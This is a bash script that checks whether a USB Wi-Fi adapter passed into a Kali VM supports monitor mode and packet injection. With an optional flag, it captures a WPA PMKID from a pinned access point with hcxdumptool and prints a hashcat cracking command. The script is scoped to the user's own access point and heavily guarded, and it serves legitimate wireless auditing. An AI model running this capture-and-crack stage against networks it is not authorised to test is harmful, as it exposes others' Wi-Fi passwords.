#!/usr/bin/env bash
# kali-wifi-passthrough-check.sh
#
# Run this INSIDE the Kali guest (not on the macOS host). It answers exactly one
# question: can this VM reach the MediaTek MT7612U well enough to do monitor-mode
# capture and frame injection, or are we about to lose an evening to the hypervisor?
#
#   Stage 1-4 : device + driver + firmware crossed the passthrough boundary
#   Stage 5   : monitor mode interface comes up
#   Stage 6   : RX works (frames actually arrive)
#   Stage 7   : TX works  <-- the decisive one, aireplay-ng -9
#   Stage 8   : end-to-end proof, only with --target
#
# Usage:
#   sudo ./kali-wifi-passthrough-check.sh [--iface wlan0] [--ssid LAB_WIFI_ROUTER]
#                                         [--target] [--out DIR]
#
#   --target   after the pass/fail stages, resolve the SSID's BSSID, capture a PMKID
#              for 60 s and convert it for hashcat. Needs the AP to be your own.
#   --out DIR  where the capture + hash are saved (default: current directory).
#
# Handling: everything written here is raw 802.11 frames or a crackable PMKID, and the
# script runs as root, so the output directory is treated as hostile territory:
#   - umask 077 -> every file is 0600, every temp dir 0700
#   - OUTDIR is canonicalized with `cd && pwd -P` FIRST, and that resolved path is both
#     what gets vetted and what gets written to. A relative --out is therefore judged
#     properly instead of being walked as a bogus absolute path, and a symlinked --out is
#     judged on its target rather than its spelling.
#   - every component of the resolved path must: exist as a directory, not be a symlink,
#     have readable permissions (unreadable = refused, fail closed), be writable by its
#     OWNER ONLY (group-write or other-write bits rejected: 0022, since group members can
#     pre-plant a path just as easily as others), and be owned by root or by you.
#   - leaf name carries 64 bits of /dev/urandom entropy, so it cannot be guessed in advance
#   - created with O_EXCL (bash noclobber) and never re-resolved; the ownership handback
#     uses chown -h so a swapped-in symlink gets changed, not its target
# Residual: this is shell, so there is a theoretical window between the exclusive create
# and the chown. It requires a local user able to write in an already-vetted OUTDIR, which
# by construction they are not. If you run this on a shared machine, skip --target and
# read the capture with sudo instead. A captured PMKID cracks offline indefinitely - keep
# --out inside this directory's captures/ (gitignored) and delete it when the engagement
# ends. Rotating the PSK does invalidate any earlier capture.
#
# Verdict meanings:
#   PARTIAL = capture will work, injection will not. PMKID/handshake capture from the
#             air is still possible; forced deauths are not. Adjust the plan, don't
#             debug the VM forever.
set -u
umask 077   # every artifact this script creates is credential-adjacent

IFACE=""; SSID=""; BSSID_OPT=""; DO_TARGET=0; MON=""; MON_MADE_BY_US=0; KEEP=0; OUTDIR="$PWD"
KEEP_RAW=0   # off: the channel-wide pcap stays in the 0700 temp dir and dies with it
NM_WAS=0     # was NetworkManager running before airmon-ng check kill? restore on exit
CHAN=1   # target sits on 2.4 GHz ch 1; also used as "-c <CHAN>a" for hcxdumptool
while [ $# -gt 0 ]; do
  case "$1" in
    --iface)  IFACE="${2:-}"; shift 2 ;;
    --ssid)   SSID="${2:-}"; shift 2 ;;
    --bssid)  BSSID_OPT="${2:-}"; shift 2 ;;
    --keep-raw) KEEP_RAW=1; shift ;;
    --target) DO_TARGET=1; shift ;;
    --out)    OUTDIR="${2:-}"; shift 2 ;;
    -h|--help) sed -n '2,35p' "$0"; exit 0 ;;
    *) echo "unknown arg: $1" >&2; exit 2 ;;
  esac
done

WORK="$(mktemp -d)"; RC=0; SAVED=""; OUTDIR_RESOLVED=""
P=0; F=0; W=0
ok()   { printf '[PASS] %s\n' "$*"; P=$((P+1)); }
bad()  { printf '[FAIL] %s\n' "$*"; F=$((F+1)); RC=1; }
warn() { printf '[WARN] %s\n' "$*"; W=$((W+1)); }
note() { printf '       %s\n' "$*"; }
head_() { printf '\n--- %s\n' "$*"; }
# >>> out-helpers (this region is extracted verbatim by bin/test-save-out.sh)
# A timestamp alone is predictable to the second, so anyone who can write in OUTDIR
# could pre-plant the leaf path. Entropy makes the plant unguessable.
rand_hex() {
  # od with a fixed -N read terminates on both GNU and BSD; `tr </dev/urandom | head -c`
  # silently returns nothing on macOS, which would drop us to the weaker fallback.
  r="$(od -An -N8 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n')"
  [ -n "$r" ] || r="$RANDOM$RANDOM$RANDOM$RANDOM"
  printf '%s' "$r"
}
_file_mode() { stat -f %Lp "$1" 2>/dev/null || stat -c %a "$1" 2>/dev/null; }
_file_uid()  { stat -f %u  "$1" 2>/dev/null || stat -c %u "$1" 2>/dev/null; }

# The race only exists if OUTDIR is writable by someone other than root/you, and the
# leaf-symlink trick only works if a component can be swapped. So vet the directory,
# component by component, before anything is created inside it.
check_outdir() {
  d="$1"
  [ -d "$d" ] || { warn "output dir '$d' is not a directory"; return 1; }
  myuid="$(id -u)"
  allow="${SUDO_UID:-$myuid}"
  # Resolve FIRST, then vet, and write to what we vetted. Three separate bugs lived
  # here: a relative input turned "captures" into "/captures" so nothing was ever
  # checked; an unset glob made a component like w*ild expand against the CWD; and
  # vetting the lexical path meant the consumer could follow a symlink we never judged.
  res="$(cd -- "$d" 2>/dev/null && pwd -P 2>/dev/null)"
  if [ -z "$res" ] || [ ! -d "$res" ]; then
    warn "cannot resolve output dir '$d' to a real directory"
    return 1
  fi
  case "$res" in
    /*) : ;;
    *) warn "resolved path is not absolute: $res"; return 1 ;;
  esac
  OUTDIR_RESOLVED="$res"
  # Vet every ancestor of the RESOLVED path, not just the leaf. A symlinked component
  # only mattered if someone else could create it, and canonicalization removes that
  # question entirely - so we judge the real directory instead of the name typed.
  # Globbing must be off: an unquoted $res would expand a component like "w*ild"
  # against the CWD, so we would vet a directory we are not writing into.
  set -f
  oldIFS="$IFS"; IFS='/'
  walk=""; verdict=0
  for comp in $res; do
    [ -n "$comp" ] || continue
    if [ -z "$walk" ]; then walk="/$comp"; else walk="$walk/$comp"; fi
    if [ ! -d "$walk" ]; then
      warn "path component is not a directory: $walk"; verdict=1; break
    fi
    if [ -L "$walk" ]; then
      warn "symlink survived canonicalization: $walk"; verdict=2; break
    fi
    m="$(_file_mode "$walk")"
    case "$m" in
      ''|*[!0-7]*) warn "cannot read permissions of $walk"; verdict=3; break ;;
    esac
    # 0022, not 0002: group members can plant a pre-empting path just as easily as
    # "other" can, and the sticky bit does not stop creation of new entries.
    if [ $(( 8#$m & 8#0022 )) -ne 0 ]; then
      warn "path component writable beyond its owner: $walk (mode $m) - a local user could race the write"
      verdict=4; break
    fi
    o="$(_file_uid "$walk")"
    case "$o" in
      0|"$allow"|"$myuid") : ;;
      *) warn "path component owned by uid $o, not root or you: $walk"; verdict=5; break ;;
    esac
  done
  IFS="$oldIFS"; set +f
  [ "$verdict" = 0 ] || return 1
  return 0
}

save_out() {
  src="$1"; pfx="$2"; sfx="$3"; SAVED=""
  [ -s "$src" ] || { note "nothing to save from $src"; return 1; }
  if ! check_outdir "$OUTDIR"; then
    warn "refusing to write there - keeping the private temp dir so the capture survives"
    KEEP=1; return 1
  fi
  rnd="$(rand_hex)"
  [ -n "$rnd" ] || rnd="$$${RANDOM}${RANDOM}"
  # Write into OUTDIR_RESOLVED - the exact string check_outdir judged - never back
  # through the caller's spelling, which may be relative or route via a symlink.
  out="$OUTDIR_RESOLVED/$pfx.$(date -u +%Y%m%dT%H%M%SZ).$rnd.$sfx"
  # set -C makes bash open with O_EXCL: fails on an existing file AND on a leaf symlink,
  # and the path is not re-resolved after creation.
  if ! ( set -C; cat "$src" > "$out" ) 2>/dev/null; then
    warn "could not create '$out' exclusively - keeping the private temp dir"
    KEEP=1; return 1
  fi
  # -h is the point here: if something did swap in a symlink in that window, change the
  # link itself and never hand ownership of its target to another user.
  if [ -n "${SUDO_UID:-}" ]; then
    chown -h "$SUDO_UID:${SUDO_GID:-$SUDO_UID}" "$out" 2>/dev/null \
      || warn "chown failed; file stays root:root 0600 - read it with sudo"
  fi
  SAVED="$out"
  note "saved $out  ($(_file_mode "$out"))"
  return 0
}
# <<< out-helpers
cleanup() {
  [ "$MON_MADE_BY_US" = 1 ] && [ -n "$MON" ] && iw dev "$MON" del >/dev/null 2>&1
  # airmon-ng check kill stops NetworkManager, and a VM's DHCP lease then expires
  # with nothing left to renew it - the guest goes dark mid-audit. Put it back.
  if [ "$NM_WAS" = 1 ]; then
    systemctl start NetworkManager >/dev/null 2>&1
    dhclient -1 -q "$(ip route 2>/dev/null | awk '/default/{print $5; exit}')" >/dev/null 2>&1
  fi
  if [ "$KEEP" = 1 ]; then
    printf '\n[KEEP] captures retained here (mode 0700, root-owned): %s\n' "$WORK"
  else
    rm -rf "$WORK"
  fi
}
trap cleanup EXIT

[ "$(id -u)" = 0 ] || { echo "must run as root (needs dmesg, iw, injection)" >&2; exit 1; }

head_ "0. environment"
uname -m | grep -q aarch64 && note "arm64 guest" || note "arch: $(uname -m)"
for t in lsusb iw airmon-ng aireplay-ng dmesg; do
  command -v "$t" >/dev/null || bad "missing tool: $t (apt install usbutils iw aircrack-ng)"
done
[ $F -eq 0 ] && ok "tooling present"

# ---------------------------------------------------------------- 1. USB boundary
head_ "1. did the device cross the passthrough boundary?"
DEV="$(lsusb -d 0e8d:7612 2>/dev/null | head -1)"
if [ -n "$DEV" ]; then
  ok "MT7612U visible to the guest"
  note "$DEV"
else
  bad "no 0e8d:7612 on the guest's USB bus"
  note "check UTM -> VM Settings -> the USB/UsbSharing entry, and that the device"
  note "is on a DIRECT port, not the Genesys hub it was sitting on."
  note "guest-visible devices:"; lsusb 2>/dev/null | sed 's/^/         /' | head -10
  head_ "verdict"; echo "FAIL - the radio never reached the VM. Nothing below can work."; exit 1
fi

# ---------------------------------------------------------------- 2. driver bound
head_ "2. driver bound?"
if iw dev >/dev/null 2>&1 && iw dev | grep -q "Interface"; then
  [ -z "$IFACE" ] && IFACE="$(iw dev | awk '/Interface /{print $2; exit}')"
  ok "wireless interface present: $IFACE"
  note "all interfaces:"; iw dev 2>/dev/null | grep Interface | sed 's/^ */         /'
else
  bad "no wireless interface -> driver not attached"
  note "mt76 modules loaded?"; lsmod | grep -i mt76 | sed 's/^/         /' || echo "         (none)"
  note "recent kernel messages:"; dmesg 2>/dev/null | grep -iE "mt76|usb" | tail -8 | sed 's/^/         /'
fi

# ---------------------------------------------------------------- 3. firmware
head_ "3. mt7662 firmware"
FW_OK=1
for f in mt7662.bin mt7662_rom_patch.bin; do
  if ls /lib/firmware/mediatek/$f /usr/lib/firmware/mediatek/$f >/dev/null 2>&1; then
    note "found $f"
  else
    FW_OK=0; bad "missing $f"
  fi
done
if [ $FW_OK = 1 ]; then
  ok "firmware files on disk"
else
  note "apt update && apt install -y firmware-misc-nonfree"
fi
if dmesg 2>/dev/null | grep -qiE "mt76.*failed to load|Direct firmware load.*mt7662"; then
  bad "kernel tried and FAILED to load mt7662 firmware"
  dmesg | grep -iE "mt7662|failed to load" | tail -4 | sed 's/^/         /'
  note "this is the classic passthrough failure: the firmware-upload control"
  note "transfers did not survive the virtualised xHCI. Re-plug the card in UTM's"
  note "USB menu and re-run, or try the other backend."
else
  ok "no firmware load errors in dmesg"
fi

# ---------------------------------------------------------------- 4. capability
head_ "4. monitor mode + injection advertised by the driver"
if iw dev "$IFACE" info >/dev/null 2>&1; then
  iw dev "$IFACE" phy info 2>/dev/null | grep -A12 "valid interface combinations" | sed 's/^/         /'
  if iw list 2>/dev/null | grep -A10 "Supported interface modes" | grep -qw monitor; then
    ok "monitor mode is supported"
  else
    bad "driver does not list monitor mode"
  fi
  if iw list 2>/dev/null | grep -qE "^\s*Enabled packet injection|monitor changed hardware beacon filter"; then
    note "kernel reports injection-capable monitor support"
  fi
else
  bad "cannot query $IFACE"
fi
iw reg get 2>/dev/null | grep -q "PL" || { warn "regdomain is not PL"; note "run: iw reg set PL"; }

# ---------------------------------------------------------------- 5. bring up monitor
head_ "5. bring up a monitor interface"
NM_WAS=0; pgrep -x NetworkManager >/dev/null 2>&1 && NM_WAS=1
airmon-ng check kill >/dev/null 2>&1
MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
if [ -n "$MON" ]; then
  ok "monitor interface exists: $MON"
else
  if airmon-ng start "$IFACE" >/dev/null 2>&1; then
    MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
  fi
  if [ -z "$MON" ]; then
    MON="mon0"
    iw dev "$IFACE" interface add "$MON" type monitor >/dev/null 2>&1 && MON_MADE_BY_US=1
  fi
  [ -n "$MON" ] && iw dev "$MON" info >/dev/null 2>&1 \
    && ok "created monitor interface: $MON" \
    || bad "could not create a monitor interface"
fi
[ -n "$MON" ] && iw dev "$MON" info >/dev/null 2>&1 && {
  ip link set "$MON" up >/dev/null 2>&1
  FREQ=$(( 2407 + 5 * CHAN ))                    # 2.4 GHz: ch1 -> 2412, ch9 -> 2452
  iw dev "$MON" set freq "$FREQ" >/dev/null 2>&1
  note "forced to 2.4 GHz ch $CHAN ($FREQ MHz)"
}

# ---------------------------------------------------------------- 6. RX
head_ "6. RX - do frames actually arrive?"
RX=0; SEEN=0; TARGET_BSSID=""; APCSV="$WORK/ad-01.csv"
# `iw dev <mon> scan` is INVALID on a monitor interface (it returns an error, not a
# list), so it can never prove RX - and stage 7 receiving replies already disproves the
# "no RX" claim. Use airodump's own survey instead; it also yields the BSSID stage 8 needs.
if command -v airodump-ng >/dev/null; then
  # NOT `timeout 25 airodump-ng`: SIGTERM leaves a defunct child and the parent keeps
  # running, which hangs the caller. SIGINT is airodump's own shutdown path and it
  # flushes the CSV on that path only.
  airodump-ng --output-format csv -w "$WORK/ad" --band bg "$MON" >/dev/null 2>&1 &
  AD=$!; i=0
  while [ "$i" -lt 25 ]; do kill -0 "$AD" 2>/dev/null || break; sleep 1; i=$((i+1)); done
  kill -INT "$AD" 2>/dev/null; sleep 2
  kill -0 "$AD" 2>/dev/null && { kill -KILL "$AD" 2>/dev/null; warn "airodump-ng needed SIGKILL"; }
  wait "$AD" 2>/dev/null
  if [ -f "$APCSV" ]; then
    SEEN="$(awk -F, 'length($1) == 17 && $1 ~ /^[0-9a-fA-F][0-9a-fA-F]:[0-9a-fA-F][0-9a-fA-F]:/ {print $1}' "$APCSV" | sort -u | wc -l)"
    SEEN="${SEEN:-0}"
    case "$SEEN" in ''|*[!0-9]*) SEEN=0 ;; esac
  fi
fi
if [ "$SEEN" -gt 0 ]; then
  ok "airdump saw $SEEN distinct MACs on 2.4 GHz - RX works"
  RX=1
  TARGET_BSSID=""
  if [ -n "$BSSID_OPT" ]; then
    TARGET_BSSID="$BSSID_OPT"
    ok "target pinned by --bssid: $TARGET_BSSID"
  elif [ -n "$SSID" ]; then
    # AP section only, EXACT ESSID equality (trimmed), and ambiguity is fatal.
    # A substring match here would happily select a neighbour: on this network
    # "LAB_WIFI_2.4" (Ralink, ch 9) sits next to the intended
    # "LAB_WIFI_ROUTER_2.4" (Broadcom, ch 1), and --ssid LAB_WIFI would have
    # attacked the wrong building.
    # Reconstruct the ESSID via ID-length (field 13), NOT by reading column 14 directly.
    # airodump does not quote the ESSID field, so an AP named "MyAP,evil" SPLITS across
    # $14/$15 - comparing $14 alone silently truncates the SSID and can match a neighbour,
    # the exact parser differential wifi-audit's Rust parser fixes. This mirrors it:
    # re-join 14..NF, strip exactly one leading pad, take ID-length bytes, and REQUIRE the
    # byte just past ID-length to be pad/comma/end (a disagreement rejects the row rather
    # than truncating a hostile SSID into a false match). Single-parser parity with Rust.
    # LC_ALL=C is load-bearing, not cosmetic: ID-length is a BYTE count (802.11), and the
    # Rust parser uses bytes[..idlen]. gawk under a UTF-8 locale makes length()/substr()
    # count CHARACTERS, so a multibyte ESSID (e.g. "AÉ") desyncs idlen from the byte offset
    # and could swallow the comma separator into the name -> wrong-target selection. C locale
    # forces byte semantics so this matcher is identical to the Rust parser on any awk/gawk.
    # Pass SSID via the ENVIRONMENT, not -v: awk -v performs BACKSLASH-ESCAPE processing on
    # its value, so an SSID containing a literal '\' or "\t" would be mangled before matching
    # (another parser differential vs Rust, which reads the bytes literally). ENVIRON is raw.
    # Also mirror Rust's control-byte gate: parse_ap_row REJECTS any row whose ESSID contains
    # C0/C1/DEL/bidi/zero-width/line-separator/BOM bytes. Without the same rejection here the
    # shell path could accept a row the Rust parser refuses -> the two disagree on the target.
    MATCHES="$(SSID="$SSID" LC_ALL=C awk -F, '
      BEGIN { ap = 1; s = ENVIRON["SSID"] }
      # MUST stay byte-for-byte in sync with Rust is_untrusted_ch() in
      # rust/wifi-audit/src/main.rs (ranges: <0x20, 0x7f-0x9f, 0x200b-0x200f,
      # 0x202a-0x202e, 0x2028, 0x2029, 0x2066-0x2069, 0xfeff, 0xfff9-0xfffb).
      # UTF-8 encodings below. If a range is added to one, add it to both.
      function untrusted(e) {
        if (e ~ /[\000-\037\177]/) return 1                    # C0 + DEL
        if (e ~ /\302[\200-\237]/) return 1                    # C1 U+0080-009F
        if (e ~ /\342\200[\213-\217]/) return 1                # U+200B-200F zero-width/LRM/RLM
        if (e ~ /\342\200[\250-\256]/) return 1                # U+2028-202E sep + bidi embedding
        if (e ~ /\342\201[\246-\251]/) return 1                # U+2066-2069 bidi ISOLATES
        if (e ~ /\357\273\277/) return 1                       # U+FEFF BOM
        if (e ~ /\357\277[\271-\273]/) return 1                # U+FFF9-FFFB interlinear annotation
        return 0
      }
      /^$/ || /Station MAC/ { ap = 0 }
      ap && length($1) == 17 && $1 ~ /^[0-9a-fA-F][0-9a-fA-F]:[0-9a-fA-F][0-9a-fA-F]:/ {
        idlen = $13 + 0
        if (idlen < 1 || idlen > 32) next
        ess = $14
        for (i = 15; i <= NF; i++) ess = ess "," $i
        sub(/^ /, "", ess)                        # airodump pads by exactly one space
        if (length(ess) < idlen) next             # too short to honour its own ID-length
        after = substr(ess, idlen + 1, 1)
        if (after != "" && after != " " && after != ",") next  # boundary must be pad/sep
        e = substr(ess, 1, idlen)
        if (untrusted(e)) next                    # parity with Rust parse_ap_row
        if (e == s) print $1
      }' "$APCSV" | sort -u)"
    N="$(printf '%s\n' "$MATCHES" | grep -c ':')"
    case "$N" in
      1) TARGET_BSSID="$(printf '%s\n' "$MATCHES" | head -1)"
         ok "target '$SSID' resolved: BSSID $TARGET_BSSID" ;;
      0) warn "no exact ESSID match for '$SSID' in this window (2.4 GHz only; try --bssid)" ;;
      *) bad "ESSID '$SSID' matches $N BSSIDs - refusing to guess which one is yours; pass --bssid"
         printf '%s\n' "$MATCHES" | sed 's/^/         /' ;;
    esac
  fi
elif command -v tcpdump >/dev/null; then
  timeout 12 tcpdump -I -i "$MON" -w "$WORK/rx.pcap" >/dev/null 2>&1
  FR="$(tcpdump -r "$WORK/rx.pcap" 2>/dev/null | wc -l)"
  if [ "${FR:-0}" -gt 20 ]; then
    ok "passive capture got $FR frames in 12 s - RX works"
    RX=1
  else
    bad "no frames received by either method - the radio is not listening"
    note "virtual USB bus dropping RX bursts: try a direct port, another port, or bare metal."
  fi
else
  bad "cannot test RX: neither airodump-ng nor tcpdump is installed"
  note "apt install aircrack-ng tcpdump"
fi

# ---------------------------------------------------------------- 7. TX / injection
head_ "7. TX / injection  <-- the decisive test"
aireplay-ng -9 "$MON" >"$WORK/inj.txt" 2>&1
grep -E "Got (answer|response)" "$WORK/inj.txt" | head -3 | sed 's/^/         /'
if grep -qiE "injection is working|This adapter (is capable|supports) of injection" "$WORK/inj.txt"; then
  ok "INJECTION WORKS - full attack set is available"
  INJ=1
elif grep -qE "0/[0-9]+ Packets were got" "$WORK/inj.txt"; then
  bad "injection failed - 0 replies received"
  grep -E "Association|Trying with|0/[0-9]+" "$WORK/inj.txt" | tail -4 | sed 's/^/         /'
  INJ=0
else
  warn "inconclusive injection result"
  tail -6 "$WORK/inj.txt" | sed 's/^/         /'
  INJ=0
fi

# ---------------------------------------------------------------- 8. end-to-end
BSSID="$TARGET_BSSID"
if [ "$DO_TARGET" = 1 ] && [ -n "$SSID" ]; then
  head_ "8. end-to-end: PMKID against the target"
  # No silent re-resolution here. A first-match fallback would defeat the ambiguity
  # refusal above: on a channel where a neighbour echoes your SSID, "resolve again"
  # just picks whichever one answers first. Unresolved means do not transmit.
  [ -z "$BSSID" ] && { bad "target unresolved - refusing to capture against an unpinned BSSID"
                       note "pass --bssid <MAC> to pin it explicitly"; }
  if [ -n "$BSSID" ]; then
    ok "target BSSID: $BSSID"
    # Flags verified against hcxdumptool 7.1.2 the hard way: output is -w (NOT -o),
    # the channel needs a band suffix (1a), and there is NO --bssid= option. A MAC BPF
    # filter made things WORSE: hcxdumptool discovers APs from received beacons, so the
    # filter that looked like scoping blinded it (its own log: "a too restrictive
    # Berkeley Packet Filter"). It therefore sees the whole channel, and the scope
    # guarantee is enforced AFTER the fact, on the hashes - see the field-4 filter.
    note "hcxdumptool for 75 s on ch $CHAN: PMKID needs no client and no deauth."
    warn "the capture is channel-wide - other APs on ch $CHAN are probed during the window"
    timeout 75 hcxdumptool -i "$MON" -c "${CHAN}a" -w "$WORK/pmkid.pcapng" --rds=2 -t 4 >"$WORK/hcx.log" 2>&1
    TB_MAC="$(printf '%s' "$BSSID" | tr -d ':-' | tr 'ABCDEF' 'abcdef')"
    ALL=0; HASHES=0
    if [ -s "$WORK/pmkid.pcapng" ] && hcxpcapngtool -o "$WORK/hash.22000" "$WORK/pmkid.pcapng" >/dev/null 2>&1; then
      ALL="$(grep -c '^WPA' "$WORK/hash.22000" 2>/dev/null)"; ALL="${ALL:-0}"
      case "$ALL" in ''|*[!0-9]*) ALL=0 ;; esac
      # In a 22000 line, field 4 is the AP MAC (colon-free, lowercase) for BOTH
      # WPA*01* (PMKID) and WPA*02* (EAPOL) records.
      awk -F'*' -v m="$TB_MAC" '$4 == m' "$WORK/hash.22000" > "$WORK/hash.target.22000" 2>/dev/null
      HASHES="$(grep -c '^WPA' "$WORK/hash.target.22000" 2>/dev/null)"; HASHES="${HASHES:-0}"
      case "$HASHES" in ''|*[!0-9]*) HASHES=0 ;; esac
    fi
    [ "$ALL" -gt "$HASHES" ] && note "discarded $((ALL - HASHES)) hash(es) belonging to other BSSIDs"
    if [ "$HASHES" -gt 0 ]; then
      if grep -q "PMKID" "$WORK/hash.target.22000" 2>/dev/null; then
        ok "PMKID captured for the pinned target only"
        # The raw pcap contains OTHER networks' crackable frames. Default: it never
        # leaves the 0700 temp dir. --keep-raw is an explicit opt-in, and it is
        # labelled as channel-wide so nobody mistakes it for a target-only capture.
        if [ "$KEEP_RAW" = 1 ]; then
          warn "--keep-raw: saving the CHANNEL-WIDE pcap (contains neighbours' frames)"
          save_out "$WORK/pmkid.pcapng" pmkid-channel pcapng
        else
          note "raw channel-wide pcap stays in the temp dir and is deleted on exit"
        fi
        save_out "$WORK/hash.target.22000" hash 22000
        if [ -n "$SAVED" ]; then
          # %q so a path containing a quote or a $ prints as a literal argument
          # instead of becoming a command line someone pastes into a root shell.
          qsaved="$(printf '%q' "$SAVED")"
          note "crack it offline (the M5 host is faster - Metal backend):"
          note "  hashcat -m 22000 -a 0 $qsaved /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule"
        fi
      else
        warn "pcap written but no PMKID inside yet (router only emits it during an
              authentication attempt) - capture a handshake instead, or re-run longer"
        [ "$KEEP_RAW" = 1 ] && save_out "$WORK/pmkid.pcapng" pmkid-nokey pcapng
      fi
    else
      bad "hcxdumptool produced nothing"
    fi
  else
    bad "could not resolve BSSID for '$SSID'"
  fi
fi

# ---------------------------------------------------------------- verdict
head_ "verdict"
printf '  PASS %d   FAIL %d   WARN %d\n' "$P" "$F" "$W"
if [ $F = 0 ] && [ "${INJ:-0}" = 1 ]; then
  echo "  GO: this VM is a full audit rig. Everything in the plan is available."
elif [ "${INJ:-0}" = 1 ]; then
  echo "  GO (with a caveat): injection works, and aireplay only reports that after it"
  echo "  RECEIVES replies - so RX is proven regardless of any failed RX probe above."
  echo "  Read the individual FAIL lines: they are method problems, not radio problems."
elif [ $RX = 1 ]; then
  echo "  PARTIAL: capture works, injection does not."
  echo "  Usable for: passive handshake capture, PMKID (often works without injection),"
  echo "  recon, client inventory, tshark analysis. Not usable for: your own deauth"
  echo "  floods. Substitute the phone you already use for forcing reconnects, or"
  echo "  boot bare metal from the T7 if you need active attacks."
else
  echo "  NO-GO: the radio is not usable in this VM. Re-plug to a direct port and"
  echo "  re-run; if stage 3 keeps failing, this is the passthrough, not you."
fi
exit $RC
